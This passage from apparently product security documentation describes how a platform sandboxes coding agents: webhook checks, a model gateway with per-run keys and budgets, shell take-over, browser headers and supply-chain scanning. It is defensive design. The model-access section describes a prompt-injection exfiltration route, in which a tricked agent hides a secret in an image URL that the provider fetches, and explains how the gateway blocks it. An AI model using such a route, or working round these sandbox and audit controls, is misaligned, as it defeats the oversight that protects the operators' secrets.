| Linear, Jira | HMAC-SHA256 of the raw body, and a timestamp no more than five minutes off, so a captured delivery can't be replayed ([issue-trackers.md](issue-trackers.md#who-can-start-work-1)) |
| GitLab | **A shared secret, not a signature**: GitLab doesn't sign, it sends the secret in `X-Gitlab-Token` ([code-hosts.md](code-hosts.md#webhooks)) |
| Azure DevOps | **A shared secret, not a signature**: a basic-auth password on the service hook ([code-hosts.md](code-hosts.md#service-hooks)) |

A shared secret proves who sent the delivery only as long as it stays secret,
and it doesn't cover the body. Serve these paths over TLS only.

- **Checked first.** The credential is compared in constant time before the
  body is parsed. A missing or wrong one gets a 401; with no secret set the
  endpoint refuses everything (503).
- **What a delivery can do.** For a repository or project a workspace is
  already connected to, and nothing else:
  - a pull request event queues the `review-pr` blueprint, under that
    workspace's setting. From the payload Gustwork keeps the pull request
    number, the base branch and two commit ids (checked to be hexadecimal);
    titles and descriptions are not stored. A review run can fetch, never
    push;
  - an issue event (a label, or a `/gustwork` comment) starts work from that
    issue, when the person who made it may: see
    [issue-trackers.md](issue-trackers.md#who-can-start-work). For a comment,
    GitHub, GitLab and Azure DevOps are asked first what the person may do in
    the repository or project; on Linear and Jira it is anyone who can label or
    comment in the mapped team or project. The issue's text reaches the agent
    fenced as untrusted data, like everything else it reads;
  - push, repository and installation events queue code search indexing,
    which only ever reads repositories Gustwork can already reach
    ([code-search.md](code-search.md));
  - a `/gustwork fix` comment on a pull request an agent opened sends that pull
    request's review feedback, with the comment's notes, to an agent that pushes
    to its branch. The code host is asked first whether the person who wrote it
    may push to the repository ([code-hosts.md](code-hosts.md));
  - merge and deployment events are recorded against the run that made the
    pull request ([deploys.md](deploys.md)).
- **Past the sign-in proxy.** `/api/webhooks/` is listed as public in
  `apps/web/proxy.ts`, because the senders have no session; the credential
  above is the only one there. So is `/api/slack/`, where Slack's requests
  are checked the same way (HMAC-SHA256 with the app's signing secret, five
  minutes at most) and start work only for a person matched to a Gustwork
  account, with that account's permissions ([integrations.md](integrations.md#slack)).
- **Whose model and budget.** Nobody starts these runs, so the workspace's
  team decides: a review uses only a model that team may use, and none is
  queued while a blocking budget of the team or the organization is used up.
  Changing the setting needs "Manage workspaces" in a workspace the person
  can see, and is recorded in the audit log.
- **Untrusted pull requests.** A review reads the diff and nothing else: no
  code from the pull request runs, and the diff reaches the reviewers fenced
  as untrusted data. On a public repository anyone can open pull requests,
  and each one costs a review; set the workspace to "Only pull requests from
  agents" or "None" if that is a concern. A push to a pull request replaces a
  review that is still queued instead of adding another.

`GUSTWORK_SANDBOX_EGRESS=open` keeps the gateway: sandboxes join the bridge
network for the internet and the internal network for git.

## Model access

Provider API keys never enter a sandbox either. Every model call, the agent's
and the reviewers', goes through the worker's model gateway
(`packages/gateway`), served on the egress proxy's port.

- **Cloud providers.** For Amazon Bedrock, Google Vertex AI and Azure OpenAI
  the gateway rewrites each call to the cloud's API and adds the cloud's
  credentials: a SigV4 signature, a Google access token, an Entra ID token or
  an API key (`packages/gateway/src/cloud.ts`, `credentials.ts`). They come
  from the worker's own identity (an IAM role, Workload Identity, a managed
  identity), so nothing long-lived is stored, or from a secret stored with the
  provider. They are only sent to the cloud's own host names, checked on
  every call, so editing a provider cannot send a token elsewhere. A hosted
  worker never uses its own identity for an organization's provider. See
  docs/cloud-providers.md.
- **Virtual keys.** Each run gets a random `hly_…` key. The sandbox sees it as
  `ANTHROPIC_API_KEY` / `OPENAI_API_KEY`, with the base URL pointing at
  `http://<proxy address>/model` (listed in `NO_PROXY`). The key is valid only
  while the run lasts and only for the run's model: a request naming another
  model gets `403`. The gateway drops whatever credential the sandbox sent and
  adds the provider's key on the way out. Claude Code's helper models are
  pinned to the run's model so its background calls stay within the key.
- **Only the run's model answers.** A call can bring in other models beside the
  one it names, whose answers would be counted at the wrong price or not at all.
  The gateway leaves those parts out, the run's model answers, and the run's
  activity says so once: models to fall back to (Claude's `fallbacks`,
  OpenRouter's `models`, presets and plugins, LiteLLM's fallbacks), and a
  provider's tools that ask a model of their own (Claude's advisor, OpenAI's
  image generation). An answer in the background is asked for as a normal one,
  since it comes without its cost. Claude Code and Codex send none of this by
  themselves. Fallbacks that an admin sets are the gateway's own (below).
- **Endpoints.** The key can call only model endpoints: `POST /v1/messages`,
  `/v1/messages/count_tokens` and `GET /v1/models` on Anthropic;
  `POST /chat/completions`, `/responses` and `GET /models` on OpenAI-compatible
  providers. Model calls must name the run's model at the top level of their
  body. Everything else, such as batches, files and fine-tuning, works on the
  provider account rather than the run (and would skip the model lock and the
  budget), so it gets `404`.
- **What the provider may open.** A call can make the provider fetch an address
  itself. A tricked agent could use that to get past the sandbox's allowed
  hosts, because a secret fits in the address of an image. So the gateway
  answers `400`, with the reason, to a call that names an image or file by URL,
  a remote MCP server, the provider's web fetch tool, a container with a network
  or one of Azure's data sources, and to the beta headers for them
  (`packages/gateway/src/reach.ts`). What agents send by themselves doesn't
  fail, but it is held to the same rule:
  - OpenAI's web search uses only the pages OpenAI has already
    (`external_web_access: false`, and Codex starts with `web_search="cached"`).
    For a server that doesn't document that setting, the tool is left out.
  - Claude's web search stays as it is, since it takes words and opens no page.
    An administrator can turn it off, or limit the domains it searches, in the
    [Claude Console](https://platform.claude.com/settings/capabilities).
  - A provider's tool that the gateway doesn't know is left out, and the run's
    activity names it once.

  With `GUSTWORK_SANDBOX_EGRESS=open` there is nothing to get around, so the
  provider may open addresses for agents too.
- **Budgets.** Every run has a token budget: the run's `token_budget`, or
  `GUSTWORK_RUN_TOKEN_BUDGET` (default 6,000,000, about four typical
  implementation runs; `0` means no limit). Input,
  cache-write and output tokens count; cache reads don't, because an agent
  re-sends its context every turn. A cost cap comes on top: the organization's
  **Cap per run** (Admin → Usage), never above `GUSTWORK_RUN_BUDGET_USD` when
  the install sets it, or that variable alone when the organization chose none.
  A model without a price is refused while a cost cap or a blocking budget
  applies, because neither could ever stop it (docs/access-and-budgets.md).
  Once a run is over, the gateway answers `402` and the run stops as *failed*
  with a message that says how much it used, also shown in its activity.
  Usage is only known when a call ends, so parallel calls are limited: a run
  may have 8 calls in flight, and each call reserves what it may spend (its
  prompt at about 4 bytes a token, plus its `max_tokens`, or 4,096 when it
  sets none). A call that doesn't fit in the budget next to the reservations
  of the calls still running gets `429` with `retry-after`, so the agent sends it
  again once they finish. A call with nothing else in flight may always go, so a
  run can overshoot by at most one response, as when calls run one after another.
  A blocking provider budget (Settings → Usage) stops sending calls to that
  provider once this month's estimated spend reaches it. When every model the
  run may use is over its budget, the gateway answers `402` and the run stops
  with that reason. The gateway also stops a run's calls once a blocking org
  or team budget reaches 105% (docs/access-and-budgets.md).
- **Fallbacks.** Admin → Models → Routing sets up to three fallback models per
  provider. A call that can't reach the provider or gets 408, 429, 5xx or 529
  is retried twice with backoff, then sent to the next fallback. The failed
  model is skipped for 60 seconds before it is tried again, so an outage costs
  one round of retries per minute, not one per call. Each switch, to a
  fallback or back, is recorded once in the run's activity. Only fallbacks that speak the same API are
  used, because the agent's client can't change protocols mid-run, and an
  agent's run leaves out those agents can't run on (docs/cloud-providers.md).
  Request errors (400, 401, 413…) go back to the agent unchanged. When every
  model the run may use is rate limited, the agent gets `429` with a
  `retry-after` of 1 to 60 seconds: what the provider asked for, or 15. A `429`
  because the account has no credit left has none and says why, since waiting
  doesn't help.
- **Errors.** When an agent gives up, the run's error starts with why its last
  model call failed and what to do about it, such as a wrong key, an account
  without credit or a model the provider doesn't have. What the agent itself
  said follows. The run's secrets and its providers' keys are cut from both.
- **Where a provider's key goes.** Only to the address it was saved for: the
  gateway, **Test connection** and `gustwork doctor` don't follow a redirect. If
  a provider repeats the key in what it answers, it is cut out before the
  sandbox, the run, `model_calls` or a log gets it (from an answer that isn't an
  error only when the key has 20 characters or more, so a model's own words stay
  whole). When a provider can't be reached, the sandbox hears which one and no
  more; the details are in `model_calls`. A key that no request can carry, for
  example one with a line break in it, is refused when it is saved, and
  `gustwork doctor` names one that was saved before.
- **Audit log.** Every request sent to a provider, including retries, is a row
  in `model_calls`: run, user, provider, model asked for and model used,
  status, input, output and cache tokens, estimated cost, latency and error.
  Requests the gateway refuses (wrong model or endpoint, over budget, too
  many in flight) are rows too, with `attempt` 0 and the gateway's status. A
  call whose client hangs up before the answer is a row with status 0 and
  "client disconnected before the response": the provider may still have
  processed it.
  Costs use the provider's prices (Admin → Models → Routing) or the built-in
  list prices of Claude, GPT and Gemini models, and count fast modes, a longer
  cache and web searches ([access-and-budgets.md](access-and-budgets.md#spend));
  models without a price show no cost. The run page shows the totals.

The gateway is reachable from any sandbox, but without a live run's key it
only answers `401`.

## Attaching to a sandbox

A person with "Take over runs" for a run (their own, their team's if they lead
it, or any with "Take over anyone's runs") can open a shell in its sandbox:
in the browser, over SSH, or from VS Code or Cursor.

- **No new way into the sandbox.** Sandboxes run no SSH server and stay on the
  internal network. The worker's terminal gateway (WebSocket) and SSH gateway
  turn each shell, command and forwarded port into a `docker exec`. Forwarded
  ports reach the sandbox's own loopback only.
- **Short-lived credentials.** The web app checks the permission (and that the
  run's workspace is one the person may open), then issues a random token and
  stores its hash in `sandbox_sessions`. A browser terminal token works once
  and for 60 seconds; the worker counts the use in one statement, so two
  connections presenting the same token cannot both get a shell. An SSH token is the SSH user name
  (`ssh -p 2222 <token>@worker`); it can open connections for 15 minutes
  because editors reconnect. Nothing is installed on anyone's machine and
  there is nothing to revoke later. Tokens end with the sandbox.
- **One driver.** A run has at most one open take-over (a unique index), so of
  two people asking at once one is told who is driving. While the run is
  going, the browser shell is only for that person, and only once the agent
  has stopped: both the web app and the worker refuse it earlier. Handing back
  closes that shell before the agent starts again. SSH can connect without pausing
  the agent; the UI advises taking over first.
- **What a shell can reach.** The same as the agent: the run's egress
  allowlist and the git gateway, so pushes are limited to the run's `gustwork/`
  branch and still pass no GitHub credential. The model API key is passed only
  to the agent process, so it is not in a person's shell environment (anything
  in the sandbox can still read it from the agent while the agent runs; see
  Known gaps). The
  shell sets `GIT_AUTHOR_*` and `GIT_COMMITTER_*` to the person, so commits
  they make are theirs. Changes they leave uncommitted are committed by
  Gustwork at the next push and go through the same secret scan.
- **Masking.** The browser terminal replaces the run's model key and proxy
  credential with `[REDACTED]`, also when a value is split across chunks. SSH
  is a byte stream for editors and is not filtered.
- **Record.** `sandbox_sessions` keeps who was issued a credential, for which
  run, how, when it was first used, how many connections it opened, from
  which address and when the last one closed. `takeovers` keeps who paused
  the agent, for how long, their note and how many files changed. Both also
  appear in the run's activity. The audit log (docs/audit-log.md) records each
  take-over, each hand-back and the first connection of every session
  ("Sandbox opened", with the address it came from), and refused attempts.
  What is typed in a shell is not recorded.
- **Kept sandboxes.** A run that works on a branch keeps its sandbox, with its
  egress and git access, for 15 minutes after it ends
  (`GUSTWORK_SANDBOX_LINGER_MINUTES`, 0 to turn off), longer while someone is
  connected or after "Keep for 1 hour".
- **Host key.** The SSH host key is derived from `GUSTWORK_SECRET_KEY`, so it is
  the same on every worker and across restarts. The run page shows its
  fingerprint when it issues SSH access.

Check a machine with `pnpm --filter @gustwork/worker check:attach` (needs
`DATABASE_URL` and `ssh`). It runs a sandbox whose agent only sleeps, takes it
over, drives it through both gateways, hands back and confirms the agent is
told what changed, the sessions are on record and the kept sandbox is removed.

Deploying: publish the worker's `GUSTWORK_ATTACH_PORT` (3200) and
`GUSTWORK_SSH_PORT` (2222, 0 turns SSH off) to the people who use Gustwork, not to
the internet. The terminal gateway speaks plain WebSocket: put TLS in front of
it and set `GUSTWORK_ATTACH_URL=wss://…`, or a page served over HTTPS cannot
connect to it.

Limits: a credential is checked when a connection opens, so removing
someone's permission does not close a shell they already have. The engine's
filesystem snapshot for the hand-back diff follows `.gitignore`, so the agent
is not shown changes to ignored files.

## Browser security headers

The web app sends these itself (`apps/web/lib/security-headers.ts`), so they are
there behind any proxy:

| Header | Value |
| --- | --- |
| `X-Content-Type-Options` | `nosniff` |
| `Content-Security-Policy` | On pages and API answers, the full policy below, with a new nonce for each request. On static files, `frame-ancestors 'none'` only |
| `X-Frame-Options` | `DENY`, the same for older browsers |
| `Referrer-Policy` | `strict-origin-when-cross-origin`; `no-referrer` on the pages an emailed sign-in or sign-up link opens |

The policy is enforced. Browsers run only the scripts that carry the
request's nonce (and those they load), and refuse inline event handlers,
`eval`, plugins, a changed `<base>`, and images, fonts and connections to
other sites. No site can put Gustwork in a frame (`frame-ancestors 'none'`).
What it leaves open, and why:

- `connect-src` allows a WebSocket to any host, because the browser
  terminal's address (`GUSTWORK_ATTACH_URL`) is a setting of each worker that
  the web app only learns from a run. Sending data out that way first needs a
  script to run, which the policy refuses.
- `style-src` allows inline styles: components set `style`, and the terminal
  adds `<style>` elements.
- There is no `form-action`: "Create GitHub App" posts to the GitHub server an
  admin names, sign-in hands over to your identity provider, and browsers
  apply `form-action` to where a form's answer redirects too.

If a page stops working with a "Refused to …" error in the browser console
mentioning the Content Security Policy, report it with that line.

`Strict-Transport-Security` (HSTS) tells browsers to use only HTTPS for the
name, for a year, so whatever terminates TLS sends it. `gustwork install` writes
it to the Caddyfile (`max-age=31536000`, this name only) with a Let's Encrypt
certificate or your own. It leaves it out for `localhost` and for
`--tls internal`, where it would lock out browsers that don't trust Caddy's root.
An existing one-server install gets it the next time you run `gustwork install`,
not from `gustwork upgrade`. HSTS covers every port of the name: anything else you serve
there over plain HTTP stops opening in browsers.

Behind your own proxy, Ingress or load balancer, add
`Strict-Transport-Security: max-age=31536000` there. Don't replace the web app's
`Content-Security-Policy` when you do.

## Supply chain and scanning

What you install, and how it is checked before it reaches you.

- **Signed releases.** Images, the Helm chart and the offline bundle are
  signed with cosign by the release workflow, and each image carries an SBOM
  and SLSA provenance. [releases.md](releases.md#verifying-a-release) shows
  how to verify them.
- **Image scan at release.** Every image is built and scanned with Trivy
  for both architectures before any is pushed. A critical vulnerability with a fix available stops
  the release.
- **Weekly scans.** [`.github/workflows/security.yml`](../.github/workflows/security.yml)
  audits the dependency tree (`pnpm audit`, failing on high and critical) and
  builds and scans every image from `main` every Monday, because advisories
  appear without the code changing. It also runs on pull requests that change
  the lockfile, a `package.json` or a Dockerfile.
- **Dependency updates.** Dependabot
  ([`.github/dependabot.yml`](../.github/dependabot.yml)) proposes updates
  monthly for npm packages, GitHub Actions and the images' base images.
- **Agent CLIs.** Claude Code and Codex are pinned in the sandbox image, so a
  rebuild never brings in a version nobody tried. They are raised by hand,
  after `gustwork check agents` has run them
  ([releases.md](releases.md#agent-clis)).
- **Secrets.** What agents push is scanned by Gustwork itself, and that
  scanner has its own suite in CI (above). Secrets committed to this
  repository are GitHub secret scanning's job: it and push protection are
  repository settings, not a workflow.
- **Small runtime images.** The web, worker and console images are built in
  two stages and hold production dependencies only: no package manager, not
  even the npm that comes with Node, and no development tools, so there is
  less to scan and less to patch.
- **Vulnerability reports** are handled as [SECURITY.md](../SECURITY.md)
  says; fixes go to the two latest minor versions.

Not there yet: third-party static analysis (CodeQL or similar) in CI, and
GitHub Actions pinned to commit hashes throughout.

## Recommended deployment

Put the web app behind a reverse proxy that terminates TLS, and set
`GUSTWORK_TRUSTED_PROXIES` to the number of proxies that append to
`X-Forwarded-For` (nginx's `$proxy_add_x_forwarded_for`, most load balancers).
The audit log takes the client IP from that many places from the right of the
header, so an address the client wrote itself is ignored. With the default of
0 no IP is recorded: the shipped `docker-compose.yml` publishes the web app
directly, Next.js doesn't expose the socket address, and it keeps any
`X-Forwarded-For` the client sent. Don't set it higher than the number of
proxies you run, or clients can choose their recorded address again.

Run the worker and sandboxes on dedicated machines, in a network segment with
no access to production, with outbound traffic restricted to an allowlist.
Install the GitHub App only on the repositories you enable.
